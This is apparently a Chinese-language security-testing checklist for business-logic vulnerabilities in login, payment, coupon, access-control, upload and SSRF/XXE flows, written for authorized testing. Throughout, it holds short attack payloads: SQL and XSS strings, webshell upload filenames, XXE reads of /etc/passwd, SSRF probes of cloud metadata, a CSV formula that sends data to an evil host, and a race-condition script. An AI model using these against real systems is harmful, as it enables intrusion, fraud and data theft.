# Business Logic Vulnerability Checklist / 业务逻辑漏洞查清单

> 配套 [SKILL.md](./SKILL.md)、[SCENARIOS.md](./SCENARIOS.md)、[METHODOLOGY.md](./METHODOLOGY.md)。每条为可 1:1 复现的最小步骤。

## 0. 合规前置
- 书面授权范围/时间/数据可触及类型清晰 — 查授权书;目标系统清单;数据采集日志路径
- 工具非"专为入侵/非法控制设计" — 工具来源(github/vendor)、用途、是否被列恶意软件
- 不接触/存储/传输真实公民个人信息 — 实名/身份证类只用授权方测试身份;导出脱敏
- 触发溢出/资源耗尽/大并发前二次确认 — 二次书面确认 + 业务低峰窗口

## 1. 登录模块
- 连续失败有限频/封禁 — Intruder 连提 5~10 次错误密码,查验证码/IP 封禁/账户锁定
- 验证码时效(≤5min)+一次性 — 取码等超时再提交;同码连续多次查仍接受
- 验证码不可响应明文回传 — 搜响应体 `code`/`randm`/`captcha` 与短信一致 〔{"randm":9759,"code":0}〕
- 无"万能验证码" — 试 000000、123456
- 登录后 Session ID 重签 — 前后对比 Cookie,SESSID 是否变化
- Cookie/Token 有 `HttpOnly`/`Secure` 无可预测序列 — DevTools 查属性;token 是否含明文 uid/role
- 无空密码/"短路"登录 — 提交 `password=`;`username=admin'/*`
- 错误提示"用户存在/不存在"统一 — 已知用户与随机用户对比文案/状态码/耗时
- 第三方/SSO 回调校验授权码与用户 ID 绑定 — 改 `uid`/`openid` 为受害者 ID 查登录至其账户
- 登录响应 `status`/`is_login`/`code` 不可前端改写冒认 — 改 `success:false`→`true`、`is_login:0`→`1` 查进受保护页
- 生物识别含活体检测 — 用合法用户静态照片/录屏替代摄像头流查判定活体
- 硬件密钥签名带时效+一次性 nonce — 重放旧签名或改 device-id 查拒绝
- `return_url`/`redirect`/`callback` 走白名单 — 改 `return_url=https://evil.com` 看 Location

## 2. 注册模块
- 后端独立校验图形/短信验证码 — Burp 删 `verifycode` 参数 replay
- 一个邮箱/手机号不能重复注册 — 同邮箱+不同 username 多次;并发同邮箱
- 注册接口防爆破(频率+图形+设备指纹) — 脚本每秒提交不同 username 查成功
- 验证码/注册 token 不在响应回传 — 抓包看是否返回 `randm`/`activation_token`
- 公众号/小程序/内部接口同样有验证码 — 试 H5 未暴露但 App 内有的接口
- 用户名/昵称做 XSS 过滤 — 填 `<script>alert(1)</script>` 登录后查主页
- 不允许 token/timestamp 重放 — 同请求改时间戳 replay
- 注销后立即重注册不继承旧权益 — 注销→同账号重注册登录查订单/余额/VIP
- 风控覆盖"多相似虚拟账户批量下单" — 注册 N 个不同邮箱但同设备/IP 账号并发薅羊毛查拦截
- 多步流程后端校验前置步骤完成 — 正常注册抓全请求,下次直发"设置密码"步查成功

## 3. 找回密码
- 重置 token 不基于弱随机数 — 看是否 `md5(rand())`;0~32768 全量字典爆破 〔Windows rand()〕
- token 一次性+短时效 — 重置成功后再用同 token 改另一密码查接受
- "目标用户"由 session 决定,不接受请求体替换 — 自己发起走到第 4 步改 body `user_id`/`email` 为受害者查成功
- 验证码与提交手机号强绑定 — 改 `phone=victim`/`mobile=A` 但 `code=自己收的码`/`B 的码` 查通过
- 改邮箱后旧 token 立即失效 — 索 token 立即改邮箱再用旧 token 查有效
- 链接绑定当前会话/设备 — 桌面索 token 移动浏览器用查完成
- 每步强校验"上一步真通过"(状态机) — 直接 POST 改密接口不带验证步骤标志位
- 短信码不写在 Cookie/响应包 — 搜 `"randm"`、`"verify_code"`
- token 不仅经 Base64 可逆编码"假装加密" — 疑似字段 base64/url decode 得明文即可直接重置
- 跨步骤令牌不可复用 — 步骤 A 拿 reset_token 跳过 B/C 直接在 D 传查成功
- 全流程差异分析挖断点 — Comparer 对比多次重置 URL/POST 体找时间戳/UID/token 可预测
- reset_token/验证码出现在 URL/HTML/JS 需高危 — grep 源码与 JS 搜 `token`、`code`、`answer`、`reset_id`

## 4. 验证码模块
- 对 IP/手机号/设备单位时间限频 — Repeater 连发 100 次同手机号查每条都发
- 高并发下不能绕限频 — Turbo Intruder `concurrentConnections=30` 同发查突破
- 不依赖 Cookie/JSESSIONID 记"已发送" — 删 Cookie replay 查再成功
- 手机号严格 trim+长度校验 — `phone=13888888888 `、`phone=8613888888888`、`phone=13888888888\r\n` 〔+86、/r/n〕
- 拒超长号被网关截断 — 提交 12 位 `138888888889` 查仍下发
- 验证码不可在响应 echo — 搜响应体含与短信一致数字
- 同验证码不可多次用 — 正确码重复 submit N 次查成功
- 长度≥6 位防爆破 — Intruder 0000~9999 全量爆破算耗时
- 无"万能码"残留 — 试 `000000`、`123456`、`888888`、`111111`
- 删 captcha 参数仍被拒 — 删 `captcha=` replay
- 验证码与当前会话/账号绑定,不跨账户复用 — A 索码,B 流程填 A 的码查通过
- 验证码用一次立即作废 — 一次成功后再次提交相同码查接受
- 接收手机号不可改为攻击者地址 — 拦截"发送验证码"把 `phone`/`email` 改攻击者地址查在攻击者侧收到

## 5. 支付与充值
- 服务端独立校验金额(不信任 `amount`/`total_price`) — 改 `amount=0.01`/`-100` 看订单生效
- 支付状态由网关回调写,不接受 `payment_status=paid` — 改 `payment_status=paid`、`is_paid=1` 看标记完成
- 数量字段为正整数(负/0/浮点拒) — `skuQty:0.02`、`FoodNum:0.01`、`quantity=-1`/`0`/`0.02` (page_00012)
- 数量上限校验防溢出 — `quantity=2147483648` 查回绕
- 优惠券面值不能负或大于商品价 — 改 coupon 〔coupon_amount=-100、>price〕
- 前端报"支付失败"但订单详情 amount 必须等于商品价 — 改券后看详情,用钱包支付
- 支付接口名/渠道走白名单 — 改 `payment_method=invalid_chan`
- 试用与购买接口完全隔离 — URL 末尾 `4`(试用)改 `3`(购买) 查仍归 0 元
- 收款人 `username`/`account_id` 由 session 决定 — 改 `username=victim` 查扣他人余额
- 充值金额精度不被四舍五入吃掉 — 充 0.019 看扣款与钱包变化
- 服务端用整数(分)非浮点 — 看响应金额 `1.99`/`199`
- 支付回调签名+时间戳+来源 IP 三重校验 — 抓真实回调本地伪造重发
- 回调接口幂等 — 同回调重放 N 次看状态/是否多次发货
- 支付完成购物车锁定 — 支付页停留另开标签加车,完成支付看发货
- 用户/订单替换攻击防护 — 下大额+小额订单,用小额通知 confirm 大额
- 多设备并发签约不获新人优惠 — 多手机同时进新人优惠支付页依次完成
- 限时活动用服务端时间 — 改请求 `time` 为活动外时间
- 关键字段签名/HMAC 覆盖所有金额参数 — 对比正常vs篡改找未签名字段
- 移动端不硬编码 RSA/MD5 密钥 — jadx 搜 `md5`、`RSA`、`SecretKey`
- `currency` 与金额联动校验 — 同请求 `currency=CNY`→`JPY/RUB/INR`,amount 不变看扣款
- 运费/手续费/优惠字段正数校验 — 改运费/手续费/折扣为负看总额冲减 〔shipping_fee=-500〕
- 编辑/换货/补差价接口重新查现价 — 生成订单→改商品 ID 为低价→支付看扣款
- 退款/取消后虚拟权益同步回收 — 跑"购买→用→退款"查积分/VIP/优惠券复原
- 收款人/商家/提现账户由 session 判定 — 拦截提现/转账改 `receiver_account`/`merchant_id` 看资金去向
- 一次成功支付仅触发一次发货/入账 — 抓成功回调 Repeater 高频重放看库存/余额多次变化
- 微利薅羊毛(利润 0.001×日调用 100 万)有总量风控 — 估算单次利差+频率+上限做累积获利测算

## 6. 优惠券、积分、礼品卡
- 单券一次性+状态绑定订单 — 建订单→关闭→重下单看券仍可用
- 同券不能并发应用到多订单 — Repeater Group "Send in parallel" 提交 20 次相同 coupon
- 券值范围严格校验 — 改面值 〔value=-100、value=999999〕
- 数组提交多张券会被拒 — 改数组形式(见 SCENARIOS.md §6.1) 〔couponid[0]=A&couponid[1]=B〕
- 积分抵扣有上限且 ≥0 — 改 `points=-1000`
- 邀请码不自循环/无限链 — 创 A/B/C 互填邀请码看返佣
- 礼品卡/兑换码并发兑换被拒 — Burp 并行重放兑换请求
- 抽奖次数/概率不可前端控制 — 改 `chance_count`、`prize_id`

## 7. 订单与购物车
- 总金额服务端用单价×数量重算 — 改 `total_amount` 看扣款
- 库存 0/接近 0 正确并发 — 多线程同购仅剩 1 件
- 状态机仅允许合法跳转 — 直接调状态 API(见 SKILL.md §6) 〔status=paid、refunded、shipped〕
- 不从已发货/完成回退待支付 — 改 status 倒退
- 订单 ID 不可枚举(UUID) — 递增 `order_id=1..N` 查他人订单
- 订单详情独立做归属校验 — A token 访问 B 的订单 ID
- 同一订单不能并发提交支付 — 并发提交相同 cart_id 查多笔扣款单笔到账
- 退货/退款不跳过商家审核 — 直接调 refund API
- 收货确认绑定真实地址/用户 — 直接调 confirm-receipt

## 8. IDOR / 越权访问
- 所有 API 走 Filter/中间件统一鉴权 — 删 Cookie 直接访问 `/api/*`
- 资源 ID 做归属校验 — A 账号访问 B 的 user_id 资源
- 角色字段(role/level)不可在 cookie/请求体改 — 改 cookie uid/role replay 〔uid=admin1〕
- RBAC 一致性：UI 删权限后 sys_menu 不残留 — 取消权限后查 sys_menu 表
- Cookie 替换不能拿管理员数据 — 普通账号 replay 用 admin Cookie
- `/admin/*` Filter 用 `getServletPath()` 非 `getRequestURI()` — 试 `/admin/;/login` 〔getRequestURI〕
- 路径 `..//` 不截断 Filter — 提交 `/admin/../../home`、`/admin/..%2F..%2F` 〔/FilterDemo/../../index.jsp〕
- 后台 URL 不暴露/不可枚举 — 试 `admin.php`、`/admin`、`/manage` 〔main.php〕
- Spring Security antMatchers 覆盖完全 — grep `@PreAuthorize`、`@RequestMapping` 〔.antMatchers("/system/menu/**").hasRole("admin")〕
- 管理员可见数据接口查来源用户角色 — user token 调 admin API
- 第三方/内部接口必须鉴权 — nmap/dirsearch 探 〔/api/internal/*〕
- Host 碰撞不暴露内部资产 — `python3 host_scan.py -d target.com -t 100`
- 邮箱/手机更换先验证旧凭证 — 拦截更换请求移除/留空旧凭证或不带验证字段 POST 〔new_email=attacker〕
- UID 与 session token 一致性 — 保持 A 的 Cookie 改 body `uid` 为 B 查返 B 数据
- 多端入口权限策略一致 — 同一受限功能各端分别测比对
- 群组操作校验操作者与目标关系 — 改 `target_uid` 为群主/非本群成员 ID 查执行
- 升降级权益权限完整切换无残留 — admin 降 user 后立即调管理 API
- 隐藏分享/礼物/活动 ID 随机化或带 ACL — 拿合法 ID 用 Intruder 递增枚举查他人数据

## 9. 实名认证、隐私合规
- 实名后状态锁定,不可"故意填错驳回再改" — 错误身份证提交,驳回后查还能改
- 错误身份证 N 次锁定或人工审核 — 连续 5 次不同错误身份证查风控
- 响应不信前端 success — 改 `success:false→true` 看放行 〔success:true〕
- 个人资料字段不可越权改他人 — 改 `user_id=victim`
- 头像/文件上传严格类型+沙箱 — 上传 `.php`/`.jsp`、含 `<!ENTITY>` 的 docx
- 数据脱敏跨接口一致 — 列泄露同字段接口比掩码 〔138****5678、1384***5678、13845**678〕
- 敏感字段不响应全量返回 — 抓登录/个人中心响应搜 `password`、`身份证`
- 接口枚举有限频+行为分析 — 递增身份证号看响应差异(length/code)

## 10. VIP/订阅/付费内容
- 资源链接服务端鉴权,不给直链 — 抓详情响应搜 `.flv`/`.mp4`/`.m3u8`/`url` 复制到 VLC 播放 〔previewPullUrl: ...flv〕
- 免费课程 ID 换付费 ID 不可绕过 — 免费课程接口 ID 换付费 ID 查同样返回
- 直链带短期签名+Referer+IP 校验 — 复制到无 Referer 环境(curl)查能下载
- VIP 时长升级幂等防重 — 多设备同时"补差价升级"完成支付看时长多倍叠加
- 降级会员后高级 API 立即拒绝 — 升级后调高级接口 OK,降级后立即调
- VIP 等级字段不可请求体改 — 改字段 〔vip_level=99〕

## 11. URL跳转/SSO/第三方系统
- 跳转参数走白名单或仅 path — `?url=https://evil.com` 查跳转
- 校验覆盖编码绕过 — `https://target.com@evil.com`、`https://target.com.evil.com`、`https://evil.com/?target.com`、`https://evil.com#target.com`、`https://[::1]/`、`https://0x7f000001/`
- OAuth 回调绑定客户端非用户输入 — 改 `redirect_uri=evil.com` 查颁发
- Webhook 回调签名+时间戳+IP 白名单 — 本地伪造回调 POST `/webhook/*`
- 第三方账户接口未授权 — 删 cookie 访问 /third/api/*
- 第三方应用版本无已知 CVE — wappalyzer/banner grab 看版本

## 12. Cookie/Token/会话
- Cookie 设 `HttpOnly`/`Secure`/`SameSite=Lax+` — DevTools 看 attributes
- Token 不可预测/枚举(≥128bit) — 多个 token 对比规律(自增/时间戳+短盐)
- Token 合理过期+单设备绑定 — 登录后 7 天再用,或多端登录查互踢
- 改密码后旧 token 立即失效 — A 登录 B 改密看 A 被踢
- Cookie 不放业务关键状态 — 查含 `role`/`is_paid`/`vip` 〔is_paid=1〕
- 改 cookie 字段不影响权限 — 改 `JSESSIONID`、`uid` 看响应
- 重置 cookie 不重置服务端验证码计数 — 删 cookie 重新请求验证码查再成功
- Token 不由客户端可控信息弱算法生成 — 抓多账户/时间 token 本地同算法生成替换访问 〔md5(username+timestamp)〕
- 退出/改密/换绑后旧 token 5 秒内失效 — 旧设备请求→新设备退出→旧设备再请求查拒绝
- 一次性 token/nonce/CSRF token 首次用即作废 — 含一次性 token 请求提交两次看第二次被拒
- Token 跨设备/跨 IP 触发风控 — A 登录拿 Token,B 设备/不同 IP/UA 用同 token 调敏感接口查拒绝

## 13. 并发竞态
- 优惠券一次性 — Repeater Group `Send in parallel` 同应用 20 次
- 礼品卡余额扣减 — Turbo Intruder concurrentConnections=30
- 限购"每人一份" — 多账号/多 IP 同时领
- 限频短信验证码 — 8.逻辑漏洞.pdf page_00016：concurrentConnections=30, requestsPerConnection=10
- 多端并发会员升级 — 逻辑漏洞checklist.pdf page_00012
- 同邮箱并发注册 — 期望"唯一性约束生效"否则双账号
- 同 cart 并发结账 — 双花

```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint, concurrentConnections=30, requestsPerConnection=10, pipeline=False)
    for i in range(30):
        engine.queue(target.req, target.baseInput, gate="race1")
    engine.openGate("race1")
```

## 14. 评论与外部输入
- 评论字段参数化 SQL + XSS 过滤 — 提交 `'`、`<script>`
- 评论需 token/session 防 CSRF — 删 referer/token 后提交
- 不可遍历评论用户 ID 拿信息 — 改 `userid=N` 查泄露
- 评论速率限制+风控 — 高频提交查拦截

## 16. 文件上传业务逻辑
> 仅针对上传业务自身逻辑。Webshell/解析/敏感文件读取请加载 `upload-insecure-files/SKILL.md`。
- 以"文件签名/魔术字"为准,不依赖 `Content-Type`/扩展名 — 改 `Content-Type=image/jpeg` body 是 PHP,查上传且解析执行
- 扩展名校验拒双扩展/大小写/点号/`;`/空字节 — `shell.php.jpg`/`shell.Php`/`shell.php%00.jpg`/`shell.php;a=1` 各跑一发 〔.php;.jpg、.php\x00.jpg〕
- 文件名规范化禁 `..`/绝对路径/控制字符 — 改 `filename=../../webshell.php` 看落地 〔filename=../../webshell.php〕
- 落地路径不可被前端字段控制 — 看请求是否含 `path`/`dir`/`category` 试改业务外路径
- 存储路径不可枚举或跨用户覆盖 — A 传 `a.png`,B 同名上传查覆盖/写入 A 路径 〔/uploads/UID/filename〕
- 解析/转换图片走沙箱并控版本 — 上传含恶意 EXIF/payload 的 JPG 触发已知 CVE 看反应
- Office/OOXML/PDF 重打包检测：xml 合法+危险节点(DDE/宏/外链)剥离 — 解压 `.docx` 改 `[Content_Types].xml` 注入外部实体/DDE 重打包上传
- XML/DTD/SVG 走专用解析器禁外部实体 — 上传含 `<!ENTITY x SYSTEM "file:///etc/passwd">` 的 SVG/docx 看响应/带外
- 解压接口限制单文件展开大小与 zip-bomb — 上传 `42.zip` 类炸弹监控 CPU/磁盘
- CSV/XLSX 公式注入过滤(=、+、-、@ 开头) — 提交 `=cmd|'/c calc'!A1`、`=HYPERLINK("http://evil/?"&A1, "click")` 看下载方表现
- 高并发上传无"上传中"窗口绕过病毒扫描 — Intruder 并发上传同恶意文件并并发请求 URL 查执行窗口
- 上传接口受频率限制和身份验证 — 删 cookie/低权限账号上传查拒绝

## 17. CSRF/SSRF/XXE/OOB 网络层逻辑
- XML 解析器禁外部实体/DTD/参数实体 — Body 注入 `<!DOCTYPE>`+`SYSTEM` 看回显 `/etc/passwd` 〔<!ENTITY x SYSTEM "file:///etc/passwd">〕
- XXE 盲注响应不回显时走带外 — Collaborator/DNSLog 配 DTD,构造参数实体→监听外联
- "导入 URL/拉图/Webhook/预览"禁 `file://`/`gopher://`/`dict://`/`jar://`/`php://` — 改 `file:///etc/passwd`、`gopher://127.0.0.1:6379/_INFO`、`http://169.254.169.254/` 看响应/带外
- URL 输入先 DNS resolve+校验,禁内网/保留段 — `http://attacker.tld`(A 记录指 169.254.169.254) 发 SSRF 重定向内网查打通 〔127.0.0.1.nip.io〕
- 重定向跟随 URL 同样走 SSRF 校验 — 攻击者域名返回 `302 Location: http://127.0.0.1:8500/` 看是否跟随
- 状态变更接口有 Anti-CSRF+SameSite+Origin/Referer — attacker.html 自动提交 form 指向目标接口,登录后访问查触发
- Webhook/回调/第三方通知校验签名+时间戳+IP 白名单 — 抓真实回调改订单号/金额直接 POST 看状态
- JSONP/跨域读接口不返回敏感用户数据 — `<script src="https://target/api/jsonp?cb=x">` 查拿到 user 数据 〔<script>〕
- 出网请求走白名单+出口防火墙 — `http://169.254.169.254/latest/meta-data/`(AWS)/`http://metadata.google.internal/` 探云元数据
- 盲注类日常标配带外平台(DNSLog/Collaborator/interactsh) — payload 嵌随机子域名监控是否被解析

## 15. 复测节奏
每项目两轮：① 从上到下跑 0~14 节勾选；② 挂红项拿到 [METHODOLOGY.md §6.1 三个追问](./METHODOLOGY.md) 复盘并验证（VIP 真增加？钱真扣别人？数据真返？）。报告按"业务影响 > 技术细节"：财损/接管/隐私 → 越权/信息泄露 → DoS/UX。

## References
- [METHODOLOGY.md](./METHODOLOGY.md) — 五阶段方法论/决策树
- [SKILL.md](./SKILL.md) — 攻击剧本
- [SCENARIOS.md](./SCENARIOS.md) — 细化场景
